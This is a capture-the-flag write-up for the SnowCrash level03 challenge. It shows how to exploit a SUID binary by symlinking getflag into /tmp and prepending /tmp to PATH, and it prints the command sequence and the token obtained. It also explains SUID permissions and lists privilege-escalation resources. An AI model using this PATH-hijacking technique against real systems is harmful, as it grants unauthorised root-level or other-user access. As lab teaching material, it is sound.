# Abstract
```shell
level03@SnowCrash:~$ ln -s /bin/getflag /tmp/echo
level03@SnowCrash:~$ export PATH="/tmp:$PATH"
level03@SnowCrash:~$ ./level03
Check flag.Here is your token : qi0maab88jeaj46qoumi7maus
```

***

# Steps

When checking the content of _level03_ home folder with `ls -l`, we can see the file `level03` and its permissions.

```shell
level03@SnowCrash:~$ ls -l
total 12
-rwsr-sr-x 1 flag03 level03 8627 Mar  5  2016 level03
```

It is noticeable that the file does not have the usual permissions that we have come to know so far, but instead of the `x` for the __owner__ and the __group__ permissions, we can see an `s`.

To further analyze the executable file we are going to copy it now to our host machine with [scp](https://github.com/hennneh/snow-crash/wiki/General-Information#scp).

~$ scp -P 4242 level03@192.168.178.44:level03 .

***

# Resources

https://unix.stackexchange.com/questions/118853/what-does-the-s-attribute-in-file-permissions-mean

https://stackoverflow.com/questions/1026066/how-to-analyze-binary-file

https://www.geeksforgeeks.org/top-10-hex-editors-for-linux/

https://hexed.it/

https://linuxjourney.com/lesson/file-permissions

https://linuxhint.com/special-permissions-suid-guid-sticky-bit/

https://www.hackingarticles.in/linux-privilege-escalation-using-path-variable/

https://man7.org/linux/man-pages/man1/ltrace.1.html#:~:text=ltrace%20is%20a%20program%20that,calls%20executed%20by%20the%20program. -> also strace

irrelevant, but interesting -> https://www.oreilly.com/library/view/ssh-the-secure/0596008953/apes12.html

also irrelevant -> https://www.commandlinux.com/man-page/man1/lesspipe.1.html

also irrelevant -> https://forum.ubuntuusers.de/topic/was-ist-initrd.img/

also irrelevant -> https://manpages.ubuntu.com/manpages/trusty/man1/rofs.1.html

also irrelevant, but maybe cool for level 4 and 12 -> https://askubuntu.com/questions/381211/what-is-the-loop-partition-in-ubuntu

THE HOLY GRAIL -> https://medium.com/r3d-buck3t/hijacking-relative-paths-in-suid-programs-fed804694e6e

fixing error with ln command -> https://unix.stackexchange.com/questions/79132/invalid-cross-device-link-while-hardlinking-in-the-same-file-system

***

# Appendix